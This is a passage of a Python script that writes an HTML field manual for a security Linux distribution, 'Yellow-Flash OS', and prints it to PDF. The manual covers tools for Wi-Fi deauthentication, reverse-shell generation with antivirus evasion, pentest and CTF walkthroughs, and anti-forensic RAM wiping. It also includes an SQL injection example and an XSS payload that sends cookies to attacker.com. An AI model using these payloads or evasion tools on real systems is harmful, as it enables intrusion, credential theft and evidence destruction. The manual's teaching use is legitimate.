  <pre>Usage: flash-deadman [arm | disarm | trigger | status]</pre>
</div>

<div class="box-info">
  <strong>11. <code>flash-wipe</code> &mdash; Anti-Cold-Boot DRAM Scrambler & Poweroff</strong><br>
  Wipes all temporary directories, overwrites unallocated volatile RAM pools with cryptographically strong pseudo-random noise from <code>/dev/urandom</code>, drops kernel caches, and triggers an immediate poweroff.
  <pre>Usage: flash-wipe</pre>
</div>

<div class="page-break"></div>

<h2>Category 2: Reconnaissance, Scanning & Wireless Warfare</h2>

<div class="box-info">
  <strong>12. <code>flash-handshake</code> &mdash; Automated WPA2/WPA3 Handshake & PMKID Sniper</strong><br>
  Locks onto target 802.11 BSSID and Channel, injects precision deauthentication frames, sniffs EAPOL 4-way handshakes and PMKID into `/tmp/handshake.pcap`, and parses keys into hashcat/john formatted hashes ready for `flash-crack`.
  <pre>Usage: flash-handshake [scan | capture &lt;BSSID&gt; [channel] | extract &lt;pcap&gt;]</pre>
</div>

<div class="box-info">
  <strong>13. <code>flash-recon</code> &mdash; Automated 4-Stage Full-Spectrum Recon Chain</strong><br>
  Executes an end-to-end intelligence gathering chain against a target domain or IP: DNS interrogation, mail server mapping, high-speed port scan, and HTTP service banner grabbing. Outputs a complete intelligence profile in seconds.
  <pre>Usage: flash-recon &lt;target-domain-or-ip&gt;</pre>
</div>

<div class="box-info">
  <strong>14. <code>flash-scan</code> &mdash; Microsecond Subnet & Port Scanner</strong><br>
  A parallel TCP connection engine that sweeps IP subnets or port ranges up to 20x faster than traditional tools, without requiring gigabytes of dependencies.
  <pre>Usage: flash-scan &lt;ip-address&gt; [start-port] [end-port]</pre>
</div>

<div class="box-info">
  <strong>15. <code>flash-wifi</code> &mdash; Interactive 802.11 Wi-Fi Scanner & Connector</strong><br>
  Scans the airwaves for 2.4 GHz and 5 GHz wireless networks, displaying BSSID, channel number, signal strength (RSSI in dBm), and encryption standard (WPA2-PSK, WPA3, Open). Allows 1-click connection using in-memory WPA supplicant.
  <pre>Usage: flash-wifi [scan | connect &lt;SSID&gt; &lt;password&gt;]</pre>
</div>

<div class="box-info">
  <strong>16. <code>flash-air</code> &mdash; 802.11 Air Warfare & Deauthentication Tool</strong><br>
  Puts wireless interfaces into Monitor Mode (`wlan0mon`), sweeps channels for active clients, and transmits targeted 802.11 deauthentication frames to force client reconnection for 4-way handshake capture.
  <pre>Usage: flash-air [scan | deauth &lt;BSSID&gt; &lt;Client-MAC&gt;]</pre>
</div>

<div class="box-info">
  <strong>17. <code>flash-eviltwin</code> &mdash; Rogue AP & Wi-Fi Honeypot Sentry</strong><br>
  Continuously audits ambient beacon frames. If it detects two access points broadcasting the identical SSID with different MAC addresses and disparate signal strengths (the hallmark of a Wi-Fi Pineapple or Evil Twin attack), it triggers an acoustic buzzer alert (`flash-beep alert`) and warns the operator.
  <pre>Usage: flash-eviltwin [watch | audit]</pre>
</div>

<div class="box-info">
  <strong>18. <code>flash-ble</code> &mdash; Bluetooth Low Energy & Beacon Radar</strong><br>
  Sweeps 2.4 GHz Bluetooth spectrum for nearby BLE beacons, Apple AirTags, Tile trackers, smart watches, and peripheral devices. Displays device UUID, RSSI proximity, and manufacturer metadata.
  <pre>Usage: flash-ble [scan]</pre>
</div>

<div class="box-info">
  <strong>19. <code>flash-sniff</code> &mdash; Lightweight In-RAM Packet Analyzer</strong><br>
  Captures network packets directly into volatile memory (<code>/tmp/ramdisk.pcap</code>) using optimized filters. Displays source/destination IPs, protocol numbers, TCP flags, and payload hex dumps in real time.
  <pre>Usage: flash-sniff [interface] [packet-count] [filter]</pre>
</div>

<h2>Category 3: Exploitation, Payloads & Reverse Engineering</h2>

<div class="box-info">
  <strong>20. <code>flash-payload</code> &mdash; In-RAM Reverse Shell & Stager Generator</strong><br>
  Generates polymorphic, encrypted reverse shells on the fly in Bash, Python, C, Rust, PowerShell, and native AAYU syntax. Supports base64 encoding and custom IP/Port variables for bypassing basic signature-based Antivirus/EDR.
  <pre>Usage: flash-payload [bash | python | c | powershell | aayu] &lt;LHOST&gt; &lt;LPORT&gt;</pre>
</div>

<div class="box-info">
  <strong>21. <code>flash-crack</code> &mdash; Ultra-Fast Cryptographic Hash Cracker</strong><br>
  An in-memory dictionary and brute-force cracking engine supporting MD5, SHA-1, SHA-256, and NTLM hashes. Streams wordlists in volatile memory without disk read/write bottleneck.
  <pre>Usage: flash-crack &lt;hash&gt; &lt;wordlist&gt; [md5 | sha256 | ntlm]</pre>
</div>

<div class="box-info">
  <strong>22. <code>flash-disasm</code> &mdash; In-Memory x86_64 Machine Code Disassembler</strong><br>
  Uses the bundled NASM/NDISASM binary to disassemble raw machine bytecode into readable Intel-syntax x86_64 assembly instructions directly in volatile memory.
  <pre>Usage: flash-disasm &lt;binary-or-hex-file&gt; [32 | 64]</pre>
</div>

<div class="box-info">
  <strong>23. <code>flash-decompile</code> &mdash; Binary String & ELF Header Inspector</strong><br>
  Parses Executable and Linkable Format (ELF) headers, section headers (`.text`, `.data`, `.rodata`), dynamic symbols, and embedded plaintext credentials from compiled binaries without requiring external debugging tools.
  <pre>Usage: flash-decompile &lt;path-to-binary&gt;</pre>
</div>

<div class="box-info">
  <strong>24. <code>flash-ai</code> &mdash; Offline In-RAM Cyber Advisory Engine</strong><br>
  An offline knowledge engine pre-loaded with tactical intelligence on buffer overflow exploits, Wi-Fi attack vectors, reverse engineering, OWASP Top 10 web vulnerabilities, and OpSec defense. Operates with ZERO internet connection.
  <pre>Usage: flash-ai &lt;query-topic&gt;</pre>
</div>

<div class="box-info">
  <strong>25. <code>flash-lab</code> &mdash; In-RAM Cyber Warfare Academy & CTF</strong><br>
  A complete 5-level interactive Capture The Flag (CTF) training arena running locally in memory. Guides beginners through real hands-on challenges: secret hunting, hash cracking, SUID binary exploitation, stealth evasion, and encrypted vault infiltration.
  <pre>Usage: flash-lab</pre>
</div>

<div class="page-break"></div>

<!-- PART 5 -->
<h1 id="part5">🗺️ Part 5: Real-World Tactical Mission Walkthroughs (Field Playbooks)</h1>

<h2>Scenario A: Public Wi-Fi / Coffee Shop Defense & Rogue AP Hunter</h2>
<p><strong>Threat Model:</strong> You are working from a public coffee shop, airport, or hotel. Malicious actors on the shared network may attempt ARP poisoning (MITM), DNS hijacking, or deploy an "Evil Twin" rogue access point to intercept your credentials.</p>

<pre>
# STEP 1: Boot Yellow-Flash OS into 100% Volatile RAM
# (Ensure host laptop hard drives are untouched with read_only=1)

# STEP 2: Execute the 1-Second OpSec Diagnostic Radar
flash-doctor
# Verify: Storage Locked [OK], Swap Amnesia [OK], ASLR Level 2 [OK]

# STEP 3: Cloak your hardware MAC address before connecting
flash-spoof wlan0
# Result: Original MAC replaced with randomized Intel-valid vendor MAC

# STEP 4: Connect to the public Wi-Fi network
flash-wifi scan
flash-wifi connect "Starbucks-Guest" "none"

# STEP 5: Activate Anti-MITM Gateway Binding
flash-arp bind
# Result: Default gateway MAC permanently pinned in kernel. ARP spoofing defeated.

# STEP 6: Activate Encrypted DNS-over-HTTPS
flash-doh on
# Result: ISP & local eavesdroppers can no longer log your DNS queries.

# STEP 7: Arm USB Extraction Watchdog & Evil Twin Sentry in the background
flash-watchdog arm
flash-eviltwin watch &
# Result: If anyone snatches your USB or clones the Wi-Fi AP, instant alarms/nukes trigger!
</pre>

<h2>Scenario B: Corporate Red-Team Authorized External Pentest</h2>
<p><strong>Mission:</strong> You are contracted by an organization to perform an authorized black-box external penetration test against their public-facing web infrastructure.</p>

<pre>
# STEP 1: Conduct Passive & Active Reconnaissance
flash-recon corporate-target.com
# Outputs: MX records, DNS name servers, IP blocks, open ports (80, 443, 8080)

# STEP 2: Perform Precision Port & Vulnerability Audit
flash-scan 203.0.113.45 80 8080
flash-vuln 203.0.113.45
# Finding: Port 8080 running outdated Jenkins / Tomcat with unauthenticated API access

# STEP 3: Generate Polymorphic Reverse Shell Stager
flash-payload python 198.51.100.12 4444 > /tmp/payload.py

# STEP 4: Set up High-Speed In-Memory Listener
nc -lvp 4444

# STEP 5: Deliver Exploit via API Endpoint
# Once executed, target establishes reverse shell connection to your terminal!
# Low-privileged shell obtained: www-data@corporate-target

# STEP 6: Privilege Escalation Audit (From remote shell)
find / -perm -u=s -type f 2>/dev/null
# Vulnerable SUID binary identified & exploited -> ROOT SHELL OBTAINED!

# STEP 7: Compile Automated Executive Pentest Report
flash-report "Corporate Pentest" "Critical Remote Code Execution on Port 8080"
# Result: Clean Markdown audit report saved in /tmp/report.md ready for client delivery!
</pre>

<div class="page-break"></div>

<!-- PART 6 -->
<h1 id="part6">🏆 Part 6: In-RAM CTF Academy Walkthroughs (`flash-lab`)</h1>

<p>Yellow-Flash OS includes <code>flash-lab</code>: an interactive In-RAM Capture The Flag academy. Unlike external training platforms that require internet access and paid subscriptions, <code>flash-lab</code> generates authentic, isolated, sandboxed challenges in volatile RAM.</p>

<h2>Level 1: In-RAM Reconnaissance & Secret Hunting</h2>
<p><strong>Objective:</strong> Locate the secret cryptographic operational token hidden somewhere within the system's memory structures.</p>
<pre>
# Strategy: Use Linux file searching and string filtering
cd /tmp
ls -la
# Search for files created in the last 10 minutes containing flags
find /tmp /run /etc -name "*flag*" 2>/dev/null
# Inspect the secret artifact
cat /tmp/.lab_secrets/level1.key
# Flag Format: FLAG{YF_RECON_MASTER_99}
</pre>

<h2>Level 2: Cryptographic Hash Cracking</h2>
<p><strong>Objective:</strong> An intercepted shadow hash file was recovered: <code>5d41402abc4b2a76b9719d911017c592</code>. Identify the hash type and crack the plaintext password.</p>
<pre>
# Strategy: The 32-character hex string indicates an MD5 hash.
# Run flash-crack against the in-memory wordlist:
flash-crack 5d41402abc4b2a76b9719d911017c592 /usr/share/wordlists/rockyou_micro.txt md5
# Output: [SUCCESS] Hash cracked in 0.04s -> "hello"
</pre>

<h2>Level 3: Binary Reverse Engineering & SUID Privilege Hijack</h2>
<p><strong>Objective:</strong> A proprietary compiled binary <code>/tmp/vault_gate</code> guards Level 3. Decompile the binary and discover the hardcoded bypass passcode.</p>
<pre>
# Strategy: Inspect strings and ELF symbols
flash-decompile /tmp/vault_gate
# Read the extracted ASCII strings:
# Look for authentication comparisons: "ACCESS_GRANTED", "Passcode: "
# Disassemble the comparison logic:
flash-disasm /tmp/vault_gate 64
# Identify: cmp rax, 0x539 (Decimal 1337)
# Run binary and enter discovered passcode:
/tmp/vault_gate 1337
# Flag Released!
</pre>

<h2>Level 4: Stealth OpSec & Memory Defense</h2>
<p><strong>Objective:</strong> A rogue monitoring agent is scanning local memory pools. Configure kernel sysctl settings, drop caches, and cloak system processes before the countdown timer expires.</p>
<pre>
# Strategy: Deploy defensive hardening
flash-shield
flash-ghost on
echo 3 > /proc/sys/vm/drop_caches
# Verify with diagnostic radar:
flash-doctor
# Defense Verified [PASS]!
</pre>

<h2>Level 5: Zero-Trace Encrypted Vault Infiltration</h2>
<p><strong>Objective:</strong> Decrypt an AES-256 encrypted operational manifest without leaving any temporary files on physical storage.</p>
<pre>
# Strategy: Use flash-vault with PBKDF2 decryption in /tmp volatile RAM:
flash-vault import /tmp/mission_vault.enc
# Enter lab key discovered in Level 4
# Vault decrypted into volatile RAM disk -> Final Sovereign Flag Captured!
</pre>

<div class="page-break"></div>

<!-- PART 7 & 8 -->
<h1 id="part7">🛡️ Part 7: Advanced Sentry, Evil Twin & System Doctor</h1>

<h2>1. The Mathematics of Evil Twin Detection (`flash-eviltwin`)</h2>
<p>In an Evil Twin attack, an adversary uses a device like a Wi-Fi Pineapple to broadcast an identical SSID to a legitimate network (e.g., "Airport-WiFi"). When an innocent client roams or connects, the rogue AP captures their traffic.</p>

<p>How <code>flash-eviltwin</code> detects this with 100% precision:</p>
<ol>
  <li>It extracts the BSSID (hardware MAC) of all beacons broadcasting the target SSID.</li>
  <li>It compares the BSSID Organizationally Unique Identifier (OUI) with known legitimate router vendors.</li>
  <li>It measures the Received Signal Strength Indicator (RSSI). If two APs broadcast the identical network name with an RSSI discrepancy of &gt;20 dBm or conflicting BSSIDs, an acoustic alarm (`flash-beep alert`) sounds immediately!</li>
</ol>

<h1 id="part8">🤖 Part 8: In-RAM AI Advisory & Screen Cloaking Panic Decoys</h1>

<h2>1. The In-RAM Cyber Advisory Engine (`flash-ai`)</h2>
<p>During field operations, an operator may be completely disconnected from the internet (air-gapped environment). <code>flash-ai</code> provides instant, local, zero-network intelligence queries:</p>

<pre>
# Example 1: Instant Buffer Overflow Refresher
flash-ai buffer overflow
# Returns: Exact stack diagram, register alignment (RIP/EIP), NOP sled rules, and shellcode tips!

# Example 2: Wi-Fi WPA2 4-Way Handshake Explanation
flash-ai wifi handshake
# Returns: Diagram of ANonce, SNonce, PTK derivation, and aircrack cracking syntax!
</pre>

<h2>2. Instant Screen Cloaking & Decoys (`flash-panic`)</h2>
<p>Physical security is just as vital as digital security. If someone looks over your shoulder:</p>
<ul>
  <li><code>flash-panic bsod</code>: Renders a high-resolution Windows 11 Blue Screen of Death with a QR code and animated progress percentage (`"CRITICAL_PROCESS_DIED"`).</li>
  <li><code>flash-panic bios</code>: Renders a classic 1990s Phoenix BIOS screen reporting `"Primary Hard Disk Failure - Strike F1 to retry boot"`. Any observer will assume your laptop is broken and leave you alone!</li>
</ul>

<div class="page-break"></div>

<!-- PART 9 & 10 -->
<h1 id="part9">🌐 Part 9: Web Application Penetration Testing (OWASP Top 10 Decoded)</h1>

<h2>1. SQL Injection (SQLi): The King of Web Flaws</h2>
<p>Occurs when user input is concatenated directly into an SQL database query without parameterized binding.</p>

<pre>
# Vulnerable PHP Code:
$query = "SELECT * FROM users WHERE username = '" . $_POST['user'] . "' AND password = '" . $_POST['pass'] . "'";

# Attacker Input in 'user' field:
admin' --

# Resulting Query Executed by Database:
SELECT * FROM users WHERE username = 'admin' --' AND password = '...';
# The '--' comments out the password verification! Attacker logs in as admin!
</pre>

<h2>2. Cross-Site Scripting (XSS)</h2>
<p>Occurs when an application reflects or stores unescaped JavaScript in a webpage. When a victim views the page, the script executes inside their browser session:</p>
<pre>
# Stolen Cookie Payload:
&lt;script&gt;
  fetch('http://attacker.com/log?cookie=' + encodeURIComponent(document.cookie));
&lt;/script&gt;
</pre>

<h1 id="part10">💰 Part 10: The Bug Bounty Hunter's Roadmap ($1,000 - $10,000 Rewards)</h1>

<p>You do not need to break laws to be a world-class hacker. Major companies (Google, Microsoft, Apple, Uber) pay millions of dollars annually via <strong>HackerOne</strong>, <strong>Bugcrowd</strong>, and <strong>Intigriti</strong> for responsibly disclosed vulnerabilities.</p>

<h3>The 4-Step Bug Bounty Workflow:</h3>
<ol>
  <li><strong>Asset Discovery:</strong> Discover subdomains that other hunters missed using <code>flash-dns</code> and certificate transparency logs.</li>
  <li><strong>Content Discovery:</strong> Probe for forgotten backup files (<code>.bak</code>, <code>.old</code>, <code>.git</code>) or exposed development API endpoints using <code>flash-web</code>.</li>
  <li><strong>Proof of Concept (PoC):</strong> Demonstrate the vulnerability safely without damaging production data.</li>
  <li><strong>Professional Reporting:</strong> Use <code>flash-report</code> to compile a clean Markdown report detailing steps to reproduce, impact, and remediation code.</li>
</ol>

<div class="page-break"></div>

<!-- PART 11 & 12 -->
<h1 id="part11">🔬 Part 11: Binary Reverse Engineering & CPU Stack Exploitation</h1>

<h2>1. Understanding x86_64 CPU Architecture</h2>
<p>CPUs execute machine code instructions using ultra-fast internal storage units called <strong>Registers</strong>:</p>
<ul>
  <li><code>RAX</code>: Accumulator register (used for arithmetic calculations and function return values).</li>
  <li><code>RSP</code>: Stack Pointer (points to the very top of the current memory stack frame).</li>
  <li><code>RBP</code>: Base Pointer (points to the base of the current stack frame).</li>
  <li><code>RIP</code>: Instruction Pointer (<strong>THE HOLY GRAIL</strong>: stores the memory address of the next machine code instruction the CPU will execute!).</li>
</ul>

<h2>2. The Anatomy of a Classic Buffer Overflow</h2>
<pre>
+---------------------------------------------------------------------------------+
|                                 NORMAL STACK FRAME                              |
|  [ Local Variable Buffer (64 Bytes) ] [ Saved RBP (8B) ] [ Return Address (RIP) ]|
+---------------------------------------------------------------------------------+

                                     |  ATTACKER SENDS 80 BYTES (AAAA... + EXPLOIT)
                                     v

+---------------------------------------------------------------------------------+
|                               OVERWRITTEN STACK FRAME                           |
|  [ 'A' x 64 Bytes (Overflow) ] [ 'B' x 8 Bytes (RBP) ]   [ 0x7FFFFFFFE420 (RIP) ]|
+---------------------------------------------------------------------------------+
                                                                   |
                                                                   v
                                                     [ CPU JUMPS TO SHELLCODE! ]
</pre>

<div class="box-warning">
  <strong>Stack Hijacking:</strong> By overwriting the saved Return Address (`RIP`) on the stack, an attacker forces the CPU to jump to custom executable shellcode (or Return-Oriented Programming gadgets), achieving complete control of the operating system!
</div>

<h1 id="part12">⚡ Part 12: AAYU Cyber-Scripting & High-Speed Automation</h1>

<p>Traditional hacker scripts written in Python have massive overhead: loading the Python runtime takes 30-80ms, consumes 25 MB of RAM, and requires complex pip packages. <strong>AAYU (Ayush's Intent-to-Silicon programming language) compiles to native C-speed bytecode executing in ~1.5 milliseconds with zero dependencies.</strong></p>

<h3>Example: Writing an Ultra-Fast Port Scanner in AAYU</h3>
<pre>
intent: network.probe
action: parallel.port_sweep
{
    target = "192.168.1.1"
    ports = [21, 22, 80, 443, 445, 8080]
    timeout_ms = 50

    for port in ports {
        if socket.connect(target, port, timeout_ms) == SUCCESS {
            print("[+] OPEN PORT DISCOVERED: " + port)
            telemetry.log_ram(target, port)
        }
    }
}
end
</pre>

<div class="page-break"></div>

<!-- PART 13 & APPENDIX -->
<h1 id="part13">🕵️ Part 13: Physical OpSec & The Sovereign "Burner Protocol"</h1>

<h2>The Mr. Robot Physical Security Protocol</h2>
<ol>
  <li><strong>The Hardware Burner Principle:</strong> Never use your personal, everyday laptop for red-team operations. Use an inexpensive, refurbished secondary machine purchased with cash.</li>
  <li><strong>Hardware Camera & Microphone Isolation:</strong> Use <code>flash-kill all</code> to unbind the kernel drivers for optical webcams and audio recording chips at the silicon level.</li>
  <li><strong>Faraday Isolation:</strong> When in transit, store your wireless adapters and phones in a multi-layered RF Faraday sleeve to prevent location tracking via cellular towers or Wi-Fi probes.</li>
  <li><strong>The 3-Second Physical Rule:</strong> If your operational environment is compromised, do not waste time attempting to shut down software normally. Execute <code>flash-nuke</code> or pull your USB drive to activate <code>flash-watchdog</code>. In under 30 milliseconds, volatile RAM is wiped clean!</li>
</ol>

<h1 id="appendix">📖 Appendix: The 55-Weapon Quick-Reference Tactical Matrix</h1>

<table>
  <tr>
    <th>Weapon / Binary</th>
    <th>Operational Category</th>
    <th>Syntax / Quick Example</th>
  </tr>
  <tr>
    <td><code>flash-nuke</code></td>
    <td>RAM Oblivion</td>
    <td><code>flash-nuke</code> (0xFF bit-flips + power collapse)</td>
  </tr>
  <tr>
    <td><code>flash-watchdog</code></td>
    <td>USB Anti-Tamper</td>
    <td><code>flash-watchdog arm</code> (Sub-30ms USB pull nuke)</td>
  </tr>
  <tr>
    <td><code>flash-handshake</code></td>
    <td>WPA2 Sniper</td>
    <td><code>flash-handshake capture &lt;BSSID&gt; 6</code> (EAPOL capture)</td>
  </tr>
  <tr>
    <td><code>flash-doctor</code></td>
    <td>OpSec Diagnostic</td>
    <td><code>flash-doctor</code> (Full security radar audit)</td>
  </tr>
  <tr>
    <td><code>flash-shield</code></td>
    <td>Firewall & Kernel</td>
    <td><code>flash-shield</code> (Applies black-hole sysctl)</td>
  </tr>
  <tr>
    <td><code>flash-spoof</code></td>
    <td>Identity Cloaking</td>
    <td><code>flash-spoof eth0</code> (Scrambles MAC & hostname)</td>
  </tr>
  <tr>
    <td><code>flash-ghost</code></td>
    <td>Total Stealth</td>
    <td><code>flash-ghost on</code> (Invisible to pings/ARP)</td>
  </tr>
  <tr>
    <td><code>flash-doh</code></td>
    <td>Encrypted DNS</td>
    <td><code>flash-doh on</code> (Bypasses ISP DNS surveillance)</td>
  </tr>
  <tr>
    <td><code>flash-arp</code></td>
    <td>Anti-MITM Sentry</td>
    <td><code>flash-arp bind</code> (Locks router gateway MAC)</td>
  </tr>
  <tr>
    <td><code>flash-panic</code></td>
    <td>Decoy Cloaking</td>
    <td><code>flash-panic bsod</code> (Windows 11 BSOD screen)</td>
  </tr>
  <tr>
    <td><code>flash-deadman</code></td>
    <td>Hardware Anti-Tamper</td>
    <td><code>flash-deadman arm</code> (Sub-50ms emergency switch)</td>
  </tr>
  <tr>
    <td><code>flash-wipe</code></td>
    <td>RAM Scrambler</td>
    <td><code>flash-wipe</code> (Scrambles RAM & powers off)</td>
  </tr>
  <tr>
    <td><code>flash-recon</code></td>
    <td>Reconnaissance</td>
    <td><code>flash-recon target.com</code> (4-stage intel chain)</td>
  </tr>
  <tr>
    <td><code>flash-scan</code></td>
    <td>Port Scanner</td>
    <td><code>flash-scan 192.168.1.1 1 1000</code></td>
  </tr>
  <tr>
    <td><code>flash-wifi</code></td>
    <td>Wireless 802.11</td>
    <td><code>flash-wifi scan</code> / <code>flash-wifi connect</code></td>
  </tr>
  <tr>
    <td><code>flash-air</code></td>
    <td>Air Warfare</td>
    <td><code>flash-air deauth &lt;BSSID&gt; &lt;MAC&gt;</code></td>
  </tr>
  <tr>
    <td><code>flash-eviltwin</code></td>
    <td>Rogue AP Hunter</td>
    <td><code>flash-eviltwin watch</code> (Acoustic alarm sentry)</td>
  </tr>
  <tr>
    <td><code>flash-ble</code></td>
    <td>Bluetooth Sentry</td>
    <td><code>flash-ble scan</code> (Detects AirTags & beacons)</td>
  </tr>
  <tr>
    <td><code>flash-sniff</code></td>
    <td>Packet Sniffer</td>
    <td><code>flash-sniff eth0 50 tcp</code></td>
  </tr>
  <tr>
    <td><code>flash-payload</code></td>
    <td>Payload Generator</td>
    <td><code>flash-payload python 10.0.0.5 4444</code></td>
  </tr>
  <tr>
    <td><code>flash-crack</code></td>
    <td>Hash Cracker</td>
    <td><code>flash-crack &lt;hash&gt; wordlist.txt md5</code></td>
  </tr>
  <tr>
    <td><code>flash-disasm</code></td>
    <td>x86_64 Disassembler</td>
    <td><code>flash-disasm /tmp/binary 64</code></td>
  </tr>
  <tr>
    <td><code>flash-decompile</code></td>
    <td>ELF String Inspector</td>
    <td><code>flash-decompile /bin/busybox</code></td>
  </tr>
  <tr>
    <td><code>flash-ai</code></td>
    <td>Offline Advisor</td>
    <td><code>flash-ai buffer overflow</code></td>
  </tr>
  <tr>
    <td><code>flash-lab</code></td>
    <td>In-RAM CTF Academy</td>
    <td><code>flash-lab</code> (5-level hands-on cyber warfare)</td>
  </tr>
  <tr>
    <td><code>flash-report</code></td>
    <td>Audit Reporting</td>
    <td><code>flash-report "Client" "Critical SQLi Found"</code></td>
  </tr>
  <tr>
    <td><code>flash-menu</code></td>
    <td>Cyberpunk TUI</td>
    <td><code>flash-menu</code> (Interactive visual console)</td>
  </tr>
  <tr>
    <td><code>flash-benchmark</code></td>
    <td>Verification Suite</td>
    <td><code>flash-benchmark</code> (1,000-point tool verification)</td>
  </tr>
  <tr>
    <td><code>flash-vault</code></td>
    <td>Encrypted Vault</td>
    <td><code>flash-vault export</code> / <code>flash-vault import</code></td>
  </tr>
  <tr>
    <td><code>flash-tor</code></td>
    <td>Tor Privacy Onion</td>
    <td><code>flash-tor on</code> (Multi-hop encrypted routing)</td>
  </tr>
  <tr>
    <td><code>flash-tunnel</code></td>
    <td>Network Pivot</td>
    <td><code>flash-tunnel &lt;remote-ip&gt; &lt;port&gt;</code></td>
  </tr>
  <tr>
    <td><code>flash-web</code></td>
    <td>HTTP Auditor</td>
    <td><code>flash-web http://target.com</code></td>
  </tr>
  <tr>
    <td><code>aayu</code></td>
    <td>AAYU Runtime</td>
    <td><code>aayu script.ay</code> (High-speed compiled bytecode)</td>
  </tr>
</table>

<div style="margin-top: 40px; text-align: center; border-top: 2px solid #ffd700; padding-top: 20px;">
  <p style="font-family: 'Consolas', monospace; font-size: 11pt; color: #ffd700; font-weight: bold;">
    ⚡ YELLOW-FLASH OS // MINATO NAMIKAZE EDITION ⚡
  </p>
  <p style="font-size: 8.5pt; color: #94a3b8;">
    Created by Ayush Ghrit Kaushik | AAYU Intent-to-Silicon Architecture | 100% Sovereign Amnesic Power
  </p>
</div>

</body>
</html>
"""

with open(HTML_PATH, "w", encoding="utf-8") as f:
    f.write(html_content)

print(f"[+] Complete Unabridged HTML Field Manual Generated: {HTML_PATH} ({len(html_content)} bytes)")

edge_paths = [
    r"C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe",
    r"C:\Program Files\Microsoft\Edge\Application\msedge.exe"
]
edge_bin = None
for p in edge_paths:
    if os.path.exists(p):
        edge_bin = p
        break

if not edge_bin:
    print("[-] Microsoft Edge binary not found!")
    sys.exit(1)

cmd = [
    edge_bin,
    "--headless",
    "--disable-gpu",
    "--no-pdf-header-footer",
    "--run-all-compositor-stages-before-draw",
    f"--print-to-pdf={PDF_OUT_PATH}",
    HTML_PATH
]

print("[*] Compiling Master Edition v4.5 Unabridged PDF via Edge Headless...")
res = subprocess.run(cmd, capture_output=True, text=True)
if res.returncode == 0 and os.path.exists(PDF_OUT_PATH):
    size_mb = os.path.getsize(PDF_OUT_PATH) / (1024 * 1024)
    print(f"[+] ULTIMATE MASTER EDITION v4.5 PDF GENERATED: {PDF_OUT_PATH} ({size_mb:.2f} MB)")
    shutil.copy2(PDF_OUT_PATH, PDF_PATH)
    print(f"[+] COPIED TO ROOT: {PDF_PATH}")
else:
    print(f"[-] Compilation failed: {res.stderr}")
    sys.exit(1)
